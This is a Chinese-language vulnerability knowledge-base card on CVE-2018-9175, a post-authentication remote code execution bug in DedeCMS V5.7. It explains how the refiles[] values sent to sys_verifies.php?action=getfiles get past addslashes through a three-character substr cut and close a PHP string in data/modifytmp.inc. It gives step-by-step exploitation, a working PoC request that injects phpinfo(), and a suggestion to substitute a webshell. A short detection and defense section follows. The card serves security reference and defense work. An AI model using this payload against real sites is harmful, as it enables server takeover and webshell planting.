---
id: web-php-rce-dedecms-sys-verifies-getfiles-refiles-write
title: DedeCMS 后台 sys_verifies.php?action=getfiles 把 refiles 写进 modifytmp.inc：substr 去前三字符 + addslashes 绕过闭合引号注入 PHP（CVE-2018-9175）
type: scenario
domain: web
path: web/php/rce
technique: dedecms-sys-verifies-refiles-file-write
tags:
- dedecms
- php
- rce
- file-write
- cve-2018-9175
- webshell
cve:
- CVE-2018-9175
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: DedeCMS V5.7（原文标注）
verification:
  verified_by: verifier-V906
  verified_at: '2026-11-17T14:03:35+08:00'
  notes: 已对照原文CVE-2018-9175第一处与图44核对：refiles[]=\%22;phpinfo();die();// 经addslashes(反斜杠+引号→3反斜杠+引号)后被substr(...,3)吃掉前3字符留下裸引号闭合modifytmp.inc字符串，页面回显phpinfo；substr+addslashes机制推导与原文payload一致；原文标题明确V5.7，卡内affected_versions=DedeCMS V5.7(原文标注)；第二处WriteEnumsCache原文仅入库截图(图43)未展示执行，跳过成卡正确；与库内其他DedeCMS后台RCE卡不同入口；未验证点：未复算生成文件全文
url: /docs/web/php/rce/web-php-rce-dedecms-sys-verifies-getfiles-refiles-write/
draft: false
kb_aliases:
- DedeCMS 后台 getshell
- CVE-2018-9175
- sys_verifies.php getfiles
- modifytmp.inc 写马
- refiles 注入
---

## 一句话结论

DedeCMS 后台文件校验功能 `/dede/sys_verifies.php?action=getfiles` 把用户提交的 `refiles[]` 数组元素去掉前 3 个字符后直接写入 `data/modifytmp.inc` 的 PHP 字符串；利用 `substr($filename,3,...)` 恰好吃掉 addslashes 的反斜杠，构造 `\%22;phpinfo();die();//` 即可闭合字符串注入任意 PHP 代码，随后该文件被同一脚本包含而执行，getshell。

## 原理

- 入口 `action == 'getfiles'` 时，脚本遍历 `$refiles`，对每个文件名执行 `$filename = substr($filename,3,strlen($filename)-3);`，再以 `fwrite($fp, '$files['.$i.'] = "'.$filename.'";'."\r\n");` 写入 `DEDEDATA.'/modifytmp.inc'`。
- DedeCMS 在 `common.inc.php` 中用 `_RunMagicQuotes` 对请求变量做 `addslashes`（非 magic_quotes 环境），所以直接提交的双引号会被转义；但随后的 `substr(...,3,...)` 会删除字符串前 3 个字符——提交 `\"`（URL 编码 `\%22`）经 addslashes 成为 `\\"` 形式，去掉前 3 个字符后正好留下未转义的 `"`。
- 闭合 `$files[$i] = "` 后写入 `;phpinfo();die();//`，`//` 注释掉模板尾部；生成的 modifytmp.inc 是合法 PHP，被 `sys_verifies.php` 自身 `include` 后执行。
- 该功能属于后台「文件校验/升级」模块，需要已登录的管理员会话（后台路径可能已被改名，原文改为 Drunkmars）。

## 触发条件

- 已获得 DedeCMS 后台管理员权限（后台目录可能被改名，需先定位）。
- `sys_verifies.php` 的文件校验功能可用，`data/` 可写。
- 目标 PHP 使用 addslashes 转义且未对 substr 后的内容再次过滤。

## 利用步骤

1. 登录后台，访问「文件校验」功能，或直接请求 `/dede/sys_verifies.php?action=getfiles`。
2. 提交 `refiles[]=123&refiles[]=\%22;phpinfo();die();//`（`\%22` 表示反斜杠+双引号，经 addslashes 与 substr 后闭合字符串）。
3. 服务端写出 `data/modifytmp.inc`，内容形如 `$files[0] = "";phpinfo();die();//";`。
4. 同一请求流程包含该文件，页面直接输出 phpinfo()，证明代码执行；把 phpinfo 替换为任意 webshell 或命令执行代码即可。
5. 若页面未执行，检查 data 目录权限与生成的 modifytmp.inc 内容，调整前缀字符数适配 substr 截断。

## PoC

```text
GET /dede/sys_verifies.php?action=getfiles&refiles[]=123&refiles[]=\%22;phpinfo();die();// HTTP/1.1
Host: target
Cookie: <管理员后台会话>
```

```text
# 生成的 data/modifytmp.inc 片段：
$files[0] = "";phpinfo();die();//";
```

## 变体与关联

- 变体：同一篇分析的 `sys_cache_up.php` → `WriteEnumsCache()` 把 `#@__sys_enum` 表的 egroup/ename 原样写入 `data/enums/<egroup>.php`，可先经 `stepselect_main.php?action=addenum_save` 把 `;phpinfo();//` 写进数据库再触发缓存生成（原文仅展示入库，未展示最终执行截图，故未单独成卡）。
- 关联：DedeCMS 其他后台写缓存/模板 getshell 卡；凡「后台可控输入写入 PHP 文件」的模块都可套用同思路。
- 边界：需要后台会话；data 目录不可写、写入后未包含、或对 substr 结果再做过滤时失效。

## 检测与防御

- 检测：`refiles[]` 含引号/分号等异常字符；data/modifytmp.inc 内容变化与包含执行；后台文件校验功能异常访问。
- 防御：后台功能仅对可信管理员开放并加二次认证；写 PHP 缓存/配置文件时使用 `var_export` 或严格字符白名单；data 目录禁止直接执行 PHP；及时升级 DedeCMS。
